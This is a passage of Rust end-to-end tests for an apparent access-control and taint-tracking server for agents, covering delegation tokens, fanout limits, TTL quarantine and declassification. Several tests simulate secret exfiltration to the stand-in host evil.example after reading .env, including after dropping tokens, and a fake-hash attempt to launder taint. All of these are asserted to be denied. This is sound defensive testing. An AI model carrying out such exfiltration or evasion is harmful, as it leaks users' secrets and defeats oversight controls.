            to_agent: "agent-msg-tx".to_string(),
            to_group: "group-tx".to_string(),
            scopes: vec![
                "fs:read:path=~/proj/public.txt".to_string(),
                "agent:message".to_string(),
            ],
            max_hops: 2,
            max_fanout: 2,
            max_total: 4,
            ttl_secs: 600,
            redelegate: false,
            cross_group_allowed: false,
            clearance: vec![],
        })
    })
    .await
    .expect("issue msg-tx root");

    cli_msg_tx.set_delegation_token(Some(root_msg_tx.token));
    let sent_msg = pdp_blocking(&cli_msg_tx, |c| {
        c.send_agent_message(
            &NodeIdentity::new("agent-msg-tx", "group-tx"),
            "agent-msg-rx",
            "group-rx",
            "task-f05-msg",
            None,
            None,
            None,
        )
    })
    .await
    .expect("msg-tx send_agent_message");
    assert_eq!(sent_msg.decision, DecisionKind::Allow);

    // Ambient `agent-msg-rx` (with NO token) is now constrained to `task-f05-msg` scope!
    let rx_after_msg_shell = cli_msg_rx
        .decide_async(shell_exec_event(
            "agent-msg-rx",
            "group-rx",
            &cli_msg_rx.next_request_id("agent-msg-rx"),
            "echo after-msg",
        ))
        .await
        .expect("msg-rx shell:exec after receiving message");
    assert_eq!(
        rx_after_msg_shell.decision,
        DecisionKind::Deny,
        "receiver of agent:message from restricted subject must inherit obligation"
    );
    assert_determining_policy(&rx_after_msg_shell, "delegation_out_of_scope");

    let rx_after_msg_pub = cli_msg_rx
        .decide_async(fs_read_event(
            "agent-msg-rx",
            "group-rx",
            &cli_msg_rx.next_request_id("agent-msg-rx"),
            "~/proj/public.txt",
            "read_content",
        ))
        .await
        .expect("msg-rx in-scope read");
    assert_eq!(rx_after_msg_pub.decision, DecisionKind::Allow);

    // 5b. Restricted subject interacts via `peers` HTTP -> ambient peer inherits obligation!
    let http_rx_before = cli_http_rx
        .decide_async(shell_exec_event(
            "agent-http-rx",
            "group-rx",
            &cli_http_rx.next_request_id("agent-http-rx"),
            "echo before-peer-http",
        ))
        .await
        .expect("http-rx ambient before peer call");
    assert_eq!(http_rx_before.decision, DecisionKind::Allow);

    let root_http_tx = pdp_blocking(&admin, |c| {
        c.issue_delegation_root(&IssueDelegationRequest {
            origin: "user-alice".to_string(),
            origin_group: None,
            task_id: "task-f05-peer".to_string(),
            parent_task_id: None,
            to_agent: "agent-http-tx".to_string(),
            to_group: "group-tx".to_string(),
            scopes: vec![
                "fs:read:path=~/proj/public.txt".to_string(),
                "http:request:host=peer-rx.internal".to_string(),
            ],
            max_hops: 2,
            max_fanout: 2,
            max_total: 4,
            ttl_secs: 600,
            redelegate: false,
            cross_group_allowed: false,
            clearance: vec![],
        })
    })
    .await
    .expect("issue http-tx root");

    let peer_call = cli_http_tx
        .decide_with_envelope_async(
            http_event(
                "agent-http-tx",
                "group-tx",
                KIND_REQUEST,
                &cli_http_tx.next_request_id("agent-http-tx"),
                "peer-rx.internal",
                8443,
                "POST",
                "/a2a",
            ),
            Some(RequestEnvelope {
                delegation_permit: Some(root_http_tx.token),
                task_id: Some("task-f05-peer".to_string()),
                ..Default::default()
            }),
        )
        .await
        .expect("http-tx call peer-rx.internal");
    assert_eq!(peer_call.decision, DecisionKind::Allow);

    let http_rx_after_shell = cli_http_rx
        .decide_async(shell_exec_event(
            "agent-http-rx",
            "group-rx",
            &cli_http_rx.next_request_id("agent-http-rx"),
            "echo after-peer-http",
        ))
        .await
        .expect("http-rx shell:exec after peer HTTP");
    assert_eq!(
        http_rx_after_shell.decision,
        DecisionKind::Deny,
        "peer receiving HTTP call from restricted subject must inherit obligation"
    );
    assert_determining_policy(&http_rx_after_shell, "delegation_out_of_scope");

    let http_rx_after_pub = cli_http_rx
        .decide_async(fs_read_event(
            "agent-http-rx",
            "group-rx",
            &cli_http_rx.next_request_id("agent-http-rx"),
            "~/proj/public.txt",
            "read_content",
        ))
        .await
        .expect("http-rx in-scope read");
    assert_eq!(http_rx_after_pub.decision, DecisionKind::Allow);

    drop(admin);
    drop(cli_a);
    drop(cli_thief);
    drop(cli_hop1);
    drop(cli_msg_tx);
    drop(cli_msg_rx);
    drop(cli_http_tx);
    drop(cli_http_rx);
    shutdown_server(shutdown, handle).await;
}

#[tokio::test(flavor = "multi_thread", worker_threads = 2)]
async fn e2e_cedar_nt_origin_group_dbox_context_and_temporal_only_fail_closed() {
    // --- Part 1: origin_group non-temporal forbid + context.dbox-dependent forbid on origin ---
    let policy = format!(
        r#"{DELEGATION_AND_IFC_EXAMPLE}

@id("forbid_origin_group_restricted")
forbid (principal, action == Box::Action::"fs:read", resource == Box::Resource::"group-origin")
when {{ context.input.path == "~/proj/origin_only_blocked.txt" }};

@id("forbid_dbox_tainted_read")
forbid (principal, action == Box::Action::"fs:read", resource)
when {{
    context has dbox &&
    context.dbox.conf.contains("secret:env") &&
    context.input.path == "~/proj/dbox_guarded.txt"
}};
"#
    );
    let registry = parse_test_registry(
        r#"
[[resources]]
id = "proj-env"
match = ["fs:~/proj/.env"]
tags = ["secret:env"]
"#,
    );

    let (pdp_url, handle, shutdown) = spawn_pdp_server_with_security(
        PdpConfig {
            initial_policy: Some(policy),
            ..PdpConfig::default()
        },
        ifc_security(
            Some(DelegationConfig::with_key("k1", DELEG_KEY_V1.to_vec())),
            registry,
            None,
        ),
        None,
    )
    .await;
    let client = make_pdp_client(&pdp_url, None);

    // Direct check: delegate in group-delegate CAN read origin_only_blocked.txt on its own.
    let direct_del = client
        .decide_async(fs_read_event(
            "agent-del",
            "group-delegate",
            &client.next_request_id("agent-del"),
            "~/proj/origin_only_blocked.txt",
            "read_content",
        ))
        .await
        .expect("delegate direct read");
    assert_eq!(direct_del.decision, DecisionKind::Allow);

    // Issue root with origin_group = Some("group-origin") -> Cedar_nt evaluates (user-origin, group-origin)!
    let root = pdp_blocking(&client, |c| {
        c.issue_delegation_root(&IssueDelegationRequest {
            origin: "user-origin".to_string(),
            origin_group: Some("group-origin".to_string()),
            task_id: "task-f06-orig".to_string(),
            parent_task_id: None,
            to_agent: "agent-del".to_string(),
            to_group: "group-delegate".to_string(),
            scopes: vec!["fs:read:path=~/proj/**".to_string()],
            max_hops: 2,
            max_fanout: 2,
            max_total: 4,
            ttl_secs: 600,
            redelegate: false,
            cross_group_allowed: true,
            clearance: vec!["*".to_string()],
        })
    })
    .await
    .expect("issue root with origin_group");

    // 1a. Non-temporal forbid on `group-origin` blocks delegate cross-group!
    let blocked_by_origin_group = client
        .decide_with_envelope_async(
            fs_read_event(
                "agent-del",
                "group-delegate",
                &client.next_request_id("agent-del"),
                "~/proj/origin_only_blocked.txt",
                "read_content",
            ),
            Some(RequestEnvelope {
                delegation_permit: Some(root.token.clone()),
                task_id: Some("task-f06-orig".to_string()),
                ..Default::default()
            }),
        )
        .await
        .expect("origin_group cross-group check");
    assert_eq!(blocked_by_origin_group.decision, DecisionKind::Deny);
    assert_determining_policy(&blocked_by_origin_group, "delegation_enforcement");
    assert!(
        blocked_by_origin_group
            .errors
            .iter()
            .any(|e| e.contains("user-origin") && e.contains("group-origin")),
        "expected origin_group Cedar_nt reason, got {:?}",
        blocked_by_origin_group.errors
    );

    // 1b. Before user-origin reads .env, delegate CAN read dbox_guarded.txt.
    let dbox_before = client
        .decide_with_envelope_async(
            fs_read_event(
                "agent-del",
                "group-delegate",
                &client.next_request_id("agent-del"),
                "~/proj/dbox_guarded.txt",
                "read_content",
            ),
            Some(RequestEnvelope {
                delegation_permit: Some(root.token.clone()),
                task_id: Some("task-f06-orig".to_string()),
                ..Default::default()
            }),
        )
        .await
        .expect("dbox_guarded before origin taint");
    assert_eq!(dbox_before.decision, DecisionKind::Allow);

    // Now user-origin reads .env directly -> acquires conf = secret:env.
    let orig_env = client
        .decide_async(fs_read_event(
            "user-origin",
            "group-origin",
            &client.next_request_id("user-origin"),
            "~/proj/.env",
            "read_content",
        ))
        .await
        .expect("origin read .env");
    assert_eq!(orig_env.decision, DecisionKind::Allow);

    // Clean delegate now hits `forbid_dbox_tainted_read` inside Cedar_nt via injected upstream context.dbox!
    let dbox_after = client
        .decide_with_envelope_async(
            fs_read_event(
                "agent-del",
                "group-delegate",
                &client.next_request_id("agent-del"),
                "~/proj/dbox_guarded.txt",
                "read_content",
            ),
            Some(RequestEnvelope {
                delegation_permit: Some(root.token),
                task_id: Some("task-f06-orig".to_string()),
                ..Default::default()
            }),
        )
        .await
        .expect("dbox_guarded after origin taint");
    assert_eq!(dbox_after.decision, DecisionKind::Deny);
    assert_determining_policy(&dbox_after, "delegation_enforcement");

    drop(client);
    shutdown_server(shutdown, handle).await;

    // --- Part 2: Temporal-only policy set MUST fail closed in Cedar_nt (default Deny) ---
    let temporal_only_policy = r#"
@id("temporal_only_forbid")
forbid (principal, action == Box::Action::"fs:read", resource)
when temporal {
    formerly within 60s Box::Action::"fs:read"::request{ input.path: "~/proj/.env" }
};
"#;
    let (url_tmp, handle_tmp, shutdown_tmp) = spawn_pdp_server_with_security(
        PdpConfig {
            initial_policy: Some(temporal_only_policy.to_string()),
            ..PdpConfig::default()
        },
        SecurityConfig {
            delegation: Some(DelegationConfig::with_key("k1", DELEG_KEY_V1.to_vec())),
            registry: Some(RegistryConfig::default()),
            legacy_sources: Vec::new(),
            runtime_controls: None,
            ifc_enabled: true,
            approval_key: None,
        },
        None,
    )
    .await;
    let c_tmp = make_pdp_client(&url_tmp, None);

    let root_tmp = pdp_blocking(&c_tmp, |c| {
        c.issue_delegation_root(&IssueDelegationRequest {
            origin: "user-alice".to_string(),
            origin_group: Some("group-origin".to_string()),
            task_id: "task-f06-temp".to_string(),
            parent_task_id: None,
            to_agent: "agent-a".to_string(),
            to_group: "group-a".to_string(),
            scopes: vec!["fs:read:path=~/proj/**".to_string()],
            max_hops: 2,
            max_fanout: 2,
            max_total: 4,
            ttl_secs: 600,
            redelegate: true,
            cross_group_allowed: true,
            clearance: vec![],
        })
    })
    .await
    .expect("issue temporal-only root");
    let child_tmp = DelegationToken::decode(&root_tmp.token)
        .unwrap()
        .attenuate(DelegationCaveat {
            to_agent: "agent-b".to_string(),
            to_group: "group-b".to_string(),
            scopes: vec!["fs:read:path=~/proj/readme.md".to_string()],
            expires_at_ns: root_tmp.expires_at_ns,
            redelegate: false,
            cross_group_allowed: false,
        })
        .unwrap()
        .encode()
        .unwrap();

    let tmp_resp = c_tmp
        .decide_with_envelope_async(
            fs_read_event(
                "agent-b",
                "group-b",
                &c_tmp.next_request_id("agent-b"),
                "~/proj/readme.md",
                "read_content",
            ),
            Some(RequestEnvelope {
                delegation_permit: Some(child_tmp),
                task_id: Some("task-f06-temp".to_string()),
                ..Default::default()
            }),
        )
        .await
        .expect("temporal-only delegated decide");
    assert_eq!(tmp_resp.decision, DecisionKind::Deny);
    assert_determining_policy(&tmp_resp, "delegation_enforcement");
    assert!(
        tmp_resp
            .errors
            .iter()
            .any(|e| e.contains("denied by non-temporal policy")),
        "temporal-only policy must fail closed in Cedar_nt, got {:?}",
        tmp_resp.errors
    );

    drop(c_tmp);
    shutdown_server(shutdown_tmp, handle_tmp).await;
}

#[tokio::test(flavor = "multi_thread", worker_threads = 2)]
async fn e2e_default_task_exempt_from_ttl_and_real_task_quarantine_persists() {
    let db_dir = tempfile::tempdir().expect("create db tempdir");
    let db_path = db_dir.path().join("f07-ttl.redb");
    let reg_base = RegistryConfig::from_toml_str(REGISTRY_EXAMPLE).expect("parse example registry");
    let short_controls = RuntimeControlsConfig {
        max_task_ttl_secs: 1,
        ..RuntimeControlsConfig::default()
    };

    let (url1, handle1, shutdown1) = spawn_pdp_server_with_security(
        PdpConfig {
            db_path: Some(db_path.clone()),
            initial_policy: Some(DELEGATION_AND_IFC_EXAMPLE.to_string()),
            ..PdpConfig::default()
        },
        ifc_security_with_controls(None, reg_base.clone(), short_controls, None),
        None,
    )
    .await;
    let c1 = make_pdp_client(&url1, None);

    // 1. Direct "default" session clean access before waiting.
    let def_before = c1
        .decide_async(http_event(
            "agent-default",
            "group-def",
            KIND_REQUEST,
            &c1.next_request_id("agent-default"),
            "evil.example",
            443,
            "GET",
            "/clean-before",
        ))
        .await
        .expect("default access before TTL");
    assert_eq!(def_before.decision, DecisionKind::Allow);

    // 2. Real task opens, reads .env, and reaches cleared vault.internal before TTL expires.
    let task_env = RequestEnvelope {
        task_id: Some("task-f07-real".to_string()),
        ..Default::default()
    };
    let real_read = c1
        .decide_with_envelope_async(
            fs_read_event(
                "agent-real",
                "group-real",
                &c1.next_request_id("agent-real"),
                "~/proj/.env",
                "read_content",
            ),
            Some(task_env.clone()),
        )
        .await
        .expect("real task read .env");
    assert_eq!(real_read.decision, DecisionKind::Allow);

    let real_vault_before = c1
        .decide_with_envelope_async(
            http_event(
                "agent-real",
                "group-real",
                KIND_REQUEST,
                &c1.next_request_id("agent-real"),
                "vault.internal",
                443,
                "POST",
                "/ok",
            ),
            Some(task_env.clone()),
        )
        .await
        .expect("real task vault before TTL");
    assert_eq!(real_vault_before.decision, DecisionKind::Allow);

    // Wait > 1.2s past max_task_ttl_secs = 1.
    tokio::time::sleep(Duration::from_millis(1_250)).await;

    // 3. Direct "default" session MUST STILL be Allowed (never globally locked out by max_task_ttl_secs)!
    let def_after = c1
        .decide_async(http_event(
            "agent-default",
            "group-def",
            KIND_REQUEST,
            &c1.next_request_id("agent-default"),
            "evil.example",
            443,
            "GET",
            "/clean-after",
        ))
        .await
        .expect("default access after TTL");
    assert_eq!(
        def_after.decision,
        DecisionKind::Allow,
        "default direct session must not expire under max_task_ttl_secs"
    );

    // 4. Real task exceeds TTL -> quarantined and denied even on cleared vault.internal!
    let real_vault_after = c1
        .decide_with_envelope_async(
            http_event(
                "agent-real",
                "group-real",
                KIND_REQUEST,
                &c1.next_request_id("agent-real"),
                "vault.internal",
                443,
                "POST",
                "/quarantined",
            ),
            Some(task_env.clone()),
        )
        .await
        .expect("real task vault after TTL");
    assert_eq!(real_vault_after.decision, DecisionKind::Deny);
    assert_determining_policy(&real_vault_after, "task_ttl_quarantine");

    drop(c1);
    shutdown_server(shutdown1, handle1).await;

    // 5. Restart server on the same DB (even with a long max_task_ttl_secs = 3600):
    // persisted quarantine MUST survive restart!
    let long_controls = RuntimeControlsConfig {
        max_task_ttl_secs: 3600,
        ..RuntimeControlsConfig::default()
    };
    let (url2, handle2, shutdown2) = spawn_pdp_server_with_security(
        PdpConfig {
            db_path: Some(db_path),
            initial_policy: None,
            ..PdpConfig::default()
        },
        ifc_security_with_controls(None, reg_base, long_controls, None),
        None,
    )
    .await;
    let c2 = make_pdp_client(&url2, None);

    let real_after_restart = c2
        .decide_with_envelope_async(
            http_event(
                "agent-real",
                "group-real",
                KIND_REQUEST,
                &c2.next_request_id("agent-real"),
                "vault.internal",
                443,
                "POST",
                "/after-restart",
            ),
            Some(task_env),
        )
        .await
        .expect("real task vault after restart");
    assert_eq!(
        real_after_restart.decision,
        DecisionKind::Deny,
        "real task quarantine must persist across PDP restart"
    );

    let state = pdp_blocking(&c2, |c| {
        c.query_taint_state(&TaintStateQuery {
            agent_id: Some("agent-real".to_string()),
            task_id: Some("task-f07-real".to_string()),
        })
    })
    .await
    .expect("query persisted quarantine state");
    assert_eq!(state.principals.len(), 1);
    assert!(state.principals[0].quarantined);
    assert!(state.principals[0].label.conf.contains("secret:env"));

    let def_after_restart = c2
        .decide_async(http_event(
            "agent-default",
            "group-def",
            KIND_REQUEST,
            &c2.next_request_id("agent-default"),
            "evil.example",
            443,
            "GET",
            "/clean-restart",
        ))
        .await
        .expect("default access after restart");
    assert_eq!(def_after_restart.decision, DecisionKind::Allow);

    drop(c2);
    shutdown_server(shutdown2, handle2).await;
}

#[tokio::test(flavor = "multi_thread", worker_threads = 2)]
async fn e2e_offline_intermediate_fanout_whitespace_task_id_and_multi_obligation_taint() {
    let ifc = RegistryConfig::from_toml_str(REGISTRY_EXAMPLE).expect("parse example ifc");
    let (pdp_url, handle, shutdown) = spawn_pdp_server_with_security(
        PdpConfig {
            initial_policy: Some(DELEGATION_AND_IFC_EXAMPLE.to_string()),
            ..PdpConfig::default()
        },
        SecurityConfig {
            delegation: Some(DelegationConfig::with_key("k1", DELEG_KEY_V1.to_vec())),
            registry: Some(ifc),
            legacy_sources: Vec::new(),
            runtime_controls: None,
            ifc_enabled: true,
            approval_key: None,
        },
        None,
    )
    .await;
    let client = make_pdp_client(&pdp_url, None);

    // 1. Offline intermediate-hop fanout enforcement (max_fanout = 1, max_hops = 3):
    // Construct two distinct hop-2 branches offline, then derive hop-3 from each and submit ONLY hop-3!
    let root_fan = pdp_blocking(&client, |c| {
        c.issue_delegation_root(&IssueDelegationRequest {
            origin: "user-alice".to_string(),
            origin_group: None,
            task_id: "task-f08-fanout".to_string(),
            parent_task_id: None,
            to_agent: "agent-a".to_string(),
            to_group: "group-a".to_string(),
            scopes: vec!["fs:read:path=~/proj/**".to_string()],
            max_hops: 3,
            max_fanout: 1,
            max_total: 10,
            ttl_secs: 600,
            redelegate: true,
            cross_group_allowed: false,
            clearance: vec![],
        })
    })
    .await
    .expect("issue max_fanout=1, max_hops=3 root");

    let tok_a = DelegationToken::decode(&root_fan.token).unwrap();
    let hop2_b1 = tok_a
        .attenuate(DelegationCaveat {
            to_agent: "agent-b1".to_string(),
            to_group: "group-a".to_string(),
            scopes: vec!["fs:read:path=~/proj/**".to_string()],
            expires_at_ns: root_fan.expires_at_ns,
            redelegate: true,
            cross_group_allowed: false,
        })
        .unwrap();
    let hop3_c1 = hop2_b1
        .attenuate(DelegationCaveat {
            to_agent: "agent-c1".to_string(),
            to_group: "group-a".to_string(),
            scopes: vec!["fs:read:path=~/proj/readme.md".to_string()],
            expires_at_ns: root_fan.expires_at_ns,
            redelegate: false,
            cross_group_allowed: false,
        })
        .unwrap()
        .encode()
        .unwrap();

    let hop2_b2 = tok_a
        .attenuate(DelegationCaveat {
            to_agent: "agent-b2".to_string(),
            to_group: "group-a".to_string(),
            scopes: vec!["fs:read:path=~/proj/**".to_string()],
            expires_at_ns: root_fan.expires_at_ns,
            redelegate: true,
            cross_group_allowed: false,
        })
        .unwrap();
    let hop3_c2 = hop2_b2
        .attenuate(DelegationCaveat {
            to_agent: "agent-c2".to_string(),
            to_group: "group-a".to_string(),
            scopes: vec!["fs:read:path=~/proj/readme.md".to_string()],
            expires_at_ns: root_fan.expires_at_ns,
            redelegate: false,
            cross_group_allowed: false,
        })
        .unwrap()
        .encode()
        .unwrap();

    // First hop-3 branch succeeds (records sig0->sig1_b1 and sig1_b1->sig2_c1).
    let ok_c1 = client
        .decide_with_envelope_async(
            fs_read_event(
                "agent-c1",
                "group-a",
                &client.next_request_id("agent-c1"),
                "~/proj/readme.md",
                "read_content",
            ),
            Some(RequestEnvelope {
                delegation_permit: Some(hop3_c1),
                task_id: Some("task-f08-fanout".to_string()),
                ..Default::default()
            }),
        )
        .await
        .expect("first hop-3 branch");
    assert_eq!(ok_c1.decision, DecisionKind::Allow);

    // Second hop-3 branch introduces a 2nd child (sig1_b2) under sig0 -> 429 DELEGATION_FANOUT_EXCEEDED!
    assert_server_error(
        client
            .decide_with_envelope_async(
                fs_read_event(
                    "agent-c2",
                    "group-a",
                    &client.next_request_id("agent-c2"),
                    "~/proj/readme.md",
                    "read_content",
                ),
                Some(RequestEnvelope {
                    delegation_permit: Some(hop3_c2),
                    task_id: Some("task-f08-fanout".to_string()),
                    ..Default::default()
                }),
            )
            .await,
        429,
        error_code::DELEGATION_FANOUT_EXCEEDED,
        "offline intermediate-hop fanout exceeded",
    );

    // 2. Whitespace task_id (" task-ws ") rejected with 403 DELEGATION_INVALID!
    for bad_tid in [" task-ws ", "task ws", "task\tws"] {
        let tid = bad_tid.to_string();
        assert_server_error(
            pdp_blocking(&client, move |c| {
                c.issue_delegation_root(&IssueDelegationRequest {
                    origin: "user-alice".to_string(),
                    origin_group: None,
                    task_id: tid,
                    parent_task_id: None,
                    to_agent: "agent-a".to_string(),
                    to_group: "group-a".to_string(),
                    scopes: vec!["fs:read:path=~/proj/**".to_string()],
                    max_hops: 1,
                    max_fanout: 1,
                    max_total: 2,
                    ttl_secs: 600,
                    redelegate: false,
                    cross_group_allowed: false,
                    clearance: vec![],
                })
            })
            .await,
            403,
            error_code::DELEGATION_INVALID,
            "whitespace task_id rejected",
        );
    }

    // 3. Multi-obligation merge preserves taint from T2 when agent drops tokens!
    let root_t1 = pdp_blocking(&client, |c| {
        c.issue_delegation_root(&IssueDelegationRequest {
            origin: "user-alice".to_string(),
            origin_group: None,
            task_id: "task-f08-t1".to_string(),
            parent_task_id: None,
            to_agent: "agent-t-parent-1".to_string(),
            to_group: "group-p".to_string(),
            scopes: vec![
                "fs:read:path=~/proj/**".to_string(),
                "http:request".to_string(),
            ],
            max_hops: 2,
            max_fanout: 2,
            max_total: 4,
            ttl_secs: 600,
            redelegate: true,
            cross_group_allowed: true,
            clearance: vec!["*".to_string()],
        })
    })
    .await
    .expect("issue T1");
    let child_t1 = DelegationToken::decode(&root_t1.token)
        .unwrap()
        .attenuate(DelegationCaveat {
            to_agent: "agent-multi-ob".to_string(),
            to_group: "group-m".to_string(),
            scopes: vec![
                "fs:read:path=~/proj/**".to_string(),
                "http:request".to_string(),
            ],
            expires_at_ns: root_t1.expires_at_ns,
            redelegate: false,
            cross_group_allowed: false,
        })
        .unwrap()
        .encode()
        .unwrap();

    let root_t2 = pdp_blocking(&client, |c| {
        c.issue_delegation_root(&IssueDelegationRequest {
            origin: "user-bob".to_string(),
            origin_group: None,
            task_id: "task-f08-t2".to_string(),
            parent_task_id: None,
            to_agent: "agent-t-parent-2".to_string(),
            to_group: "group-p".to_string(),
            scopes: vec![
                "fs:read:path=~/proj/**".to_string(),
                "http:request".to_string(),
            ],
            max_hops: 2,
            max_fanout: 2,
            max_total: 4,
            ttl_secs: 600,
            redelegate: true,
            cross_group_allowed: true,
            clearance: vec!["secret:env:*".to_string()],
        })
    })
    .await
    .expect("issue T2");
    let child_t2 = DelegationToken::decode(&root_t2.token)
        .unwrap()
        .attenuate(DelegationCaveat {
            to_agent: "agent-multi-ob".to_string(),
            to_group: "group-m".to_string(),
            scopes: vec![
                "fs:read:path=~/proj/**".to_string(),
                "http:request".to_string(),
            ],
            expires_at_ns: root_t2.expires_at_ns,
            redelegate: false,
            cross_group_allowed: false,
        })
        .unwrap()
        .encode()
        .unwrap();

    // Register BOTH T1 and T2 obligations on `agent-multi-ob` from their respective parents.
    let ho1 = pdp_blocking(&client, move |c| {
        c.handoff(
            &NodeIdentity::new("agent-t-parent-1", "group-p"),
            "agent-multi-ob",
            "group-m",
            "task-f08-t1",
            Some(child_t1),
            None,
        )
    })
    .await
    .expect("handoff T1");
    assert_eq!(ho1.decision, DecisionKind::Allow);

    let child_t2_for_ho = child_t2.clone();
    let ho2 = pdp_blocking(&client, move |c| {
        c.handoff(
            &NodeIdentity::new("agent-t-parent-2", "group-p"),
            "agent-multi-ob",
            "group-m",
            "task-f08-t2",
            Some(child_t2_for_ho),
            None,
        )
    })
    .await
    .expect("handoff T2");
    assert_eq!(ho2.decision, DecisionKind::Allow);

    // Taint `agent-multi-ob` specifically in T2 by reading ~/proj/.env with T2's token.
    let t2_env = client
        .decide_with_envelope_async(
            fs_read_event(
                "agent-multi-ob",
                "group-m",
                &client.next_request_id("agent-multi-ob"),
                "~/proj/.env",
                "read_content",
            ),
            Some(RequestEnvelope {
                delegation_permit: Some(child_t2),
                task_id: Some("task-f08-t2".to_string()),
                ..Default::default()
            }),
        )
        .await
        .expect("agent-multi-ob read .env under T2");
    assert_eq!(t2_env.decision, DecisionKind::Allow);

    // Drop ALL tokens (envelope = None) and attempt outbound HTTP -> T2 taint MUST NOT be lost!
    let drop_exfil = client
        .decide_async(http_event(
            "agent-multi-ob",
            "group-m",
            KIND_REQUEST,
            &client.next_request_id("agent-multi-ob"),
            "evil.example",
            443,
            "POST",
            "/multi-ob-leak",
        ))
        .await
        .expect("agent-multi-ob dropped token exfil");
    assert_eq!(
        drop_exfil.decision,
        DecisionKind::Deny,
        "merging T1/T2 obligations must preserve T2 taint when tokens are dropped"
    );
    assert_determining_policy(&drop_exfil, "global_ifc_conf_egress_guard");

    drop(client);
    shutdown_server(shutdown, handle).await;
}

#[cfg(unix)]
#[tokio::test(flavor = "multi_thread", worker_threads = 4)]
async fn e2e_file_hash_hardlink_delete_symlink_and_d12_return_flow() {
    use std::os::unix::fs::MetadataExt as _;

    // --- Part 1: File declassification fake-hash anti-laundering & D12 return flow ---
    let registry_d = parse_test_registry(
        r#"
[[agents]]
id = "redactor"
roles = ["env-redactor"]
require_delegation = false

[[resources]]
id = "proj-env"
match = ["fs:~/proj/.env"]
tags = ["secret:env"]
"#,
    );
    let deleg_cfg = DelegationConfig::with_key("k1", DELEG_KEY_V1.to_vec());
    let auth = AuthConfig {
        admin_token: Some("adm-f09".to_string()),
        scoped_tokens: vec![
            ScopedToken {
                token: "tok-a".to_string(),
                agent_id: "agent-a".to_string(),
                group_id: "group-a".to_string(),
            },
            ScopedToken {
                token: "tok-red".to_string(),
                agent_id: "redactor".to_string(),
                group_id: "sys".to_string(),
            },
            ScopedToken {
                token: "tok-r1".to_string(),
                agent_id: "agent-r1".to_string(),
                group_id: "group-r".to_string(),
            },
            ScopedToken {
                token: "tok-r2".to_string(),
                agent_id: "agent-r2".to_string(),
                group_id: "group-r".to_string(),
            },
            ScopedToken {
                token: "tok-high".to_string(),
                agent_id: "agent-high".to_string(),
                group_id: "group-high".to_string(),
            },
            ScopedToken {
                token: "tok-low-msg".to_string(),
                agent_id: "agent-low-msg".to_string(),
                group_id: "group-low".to_string(),
            },
            ScopedToken {
                token: "tok-low-file".to_string(),
                agent_id: "agent-low-file".to_string(),
                group_id: "group-low".to_string(),
            },
        ],
    };

    let (url_d, handle_d, shutdown_d) = spawn_pdp_server_with_security(
        PdpConfig {
            initial_policy: Some(DELEGATION_AND_IFC_EXAMPLE.to_string()),
            ..PdpConfig::default()
        },
        ifc_security(Some(deleg_cfg), registry_d, Some(APPROVAL_KEY.to_vec())),
        Some(auth),
    )
    .await;

    let admin = make_pdp_client(&url_d, Some("adm-f09"));
    let cli_a = make_pdp_client(&url_d, Some("tok-a"));
    let cli_red = make_pdp_client(&url_d, Some("tok-red"));
    let cli_r1 = make_pdp_client(&url_d, Some("tok-r1"));
    let cli_r2 = make_pdp_client(&url_d, Some("tok-r2"));
    let cli_high = make_pdp_client(&url_d, Some("tok-high"));
    let cli_low_msg = make_pdp_client(&url_d, Some("tok-low-msg"));
    let cli_low_file = make_pdp_client(&url_d, Some("tok-low-file"));

    // 1a. Recorded file hash mismatch -> declassify rejected with 403 DECLASSIFY_FORBIDDEN.
    let a_env = cli_a
        .decide_async(fs_read_event(
            "agent-a",
            "group-a",
            &cli_a.next_request_id("agent-a"),
            "~/proj/.env",
            "read_content",
        ))
        .await
        .expect("agent-a read .env");
    assert_eq!(a_env.decision, DecisionKind::Allow);

    let real_sha = sha256_hex(b"real-secret-file-body");
    let fake_sha = sha256_hex(b"fake-sanitized-body");
    let f1_meta = FileObjectMeta::new(11, 1001, 0);
    let w1_id = cli_a.next_request_id("w1");
    let w1_dec = cli_a
        .decide_with_envelope_async(
            fs_write_event("agent-a", "group-a", &w1_id, "~/proj/recorded.txt"),
            Some(RequestEnvelope {
                file_meta: Some(f1_meta),
                ..Default::default()
            }),
        )
        .await
        .expect("decide write recorded.txt");
    assert_eq!(w1_dec.decision, DecisionKind::Allow);

    let w1_rec_ev = build_event(
        &NodeIdentity::new("agent-a", "group-a"),
        ACTION_FS_WRITE,
        KIND_RESPONSE,
        &w1_id,
        &[
            ("path", Value::String("~/proj/recorded.txt".to_string())),
            (
                "operation",
                entity_value(FS_WRITE_OPERATION_TYPE, "write_content"),
            ),
        ],
        Some(&[("result", entity_value(FS_RESPONSE_RESULT_TYPE, "completed"))]),
    );
    cli_a
        .record_with_envelope_async(
            w1_rec_ev,
            Some(RequestEnvelope {
                file_meta: Some(f1_meta),
                file_content_sha256: Some(real_sha.clone()),
                ..Default::default()
            }),
        )
        .await
        .expect("record write recorded.txt with real sha");

    let fake_declass_req = DeclassifyRequest {
        object_id: "~/proj/recorded.txt".to_string(),
        object_version: None,
        workspace_id: None,
        content_sha256: fake_sha.clone(),
        from_label: TaintLabel::from_tags(["secret:env"], Vec::<&str>::new()),
        to_label: TaintLabel::empty(),
        requester: "agent-r1".to_string(),
        reason: "fake-hash-attempt".to_string(),
        release_approval: None,
        delegation_permit: None,
    };
    assert_server_error(
        pdp_blocking(&cli_red, move |c| c.declassify(&fake_declass_req)).await,
        403,
        error_code::DECLASSIFY_FORBIDDEN,
        "file declassify with fake content_sha256",
    );

    let r1_read = cli_r1
        .decide_with_envelope_async(
            fs_read_event(
                "agent-r1",
                "group-r",
                &cli_r1.next_request_id("agent-r1"),
                "~/proj/recorded.txt",
                "read_content",
            ),
            Some(RequestEnvelope {
                file_meta: Some(f1_meta),
                file_content_sha256: Some(real_sha.clone()),
                ..Default::default()
            }),
        )
        .await
        .expect("r1 read recorded.txt");
    assert_eq!(r1_read.decision, DecisionKind::Allow);
    let r1_exfil = cli_r1
        .decide_async(http_event(
            "agent-r1",
            "group-r",
            KIND_REQUEST,
            &cli_r1.next_request_id("agent-r1"),
            "evil.example",
            443,
            "POST",
            "/leak",
        ))
        .await
        .expect("r1 exfil");
    assert_eq!(r1_exfil.decision, DecisionKind::Deny);

    // 1b. File without recorded digest yet: declassify with fake hash MUST NOT wipe base file taint!
    let f2_meta = FileObjectMeta::new(11, 1002, 0);
    let w2_dec = cli_a
        .decide_with_envelope_async(
            fs_write_event(
                "agent-a",
                "group-a",
                &cli_a.next_request_id("w2"),
                "~/proj/unrecorded.txt",
            ),
            Some(RequestEnvelope {
                file_meta: Some(f2_meta),
                ..Default::default()
            }),
        )
        .await
        .expect("decide write unrecorded.txt");
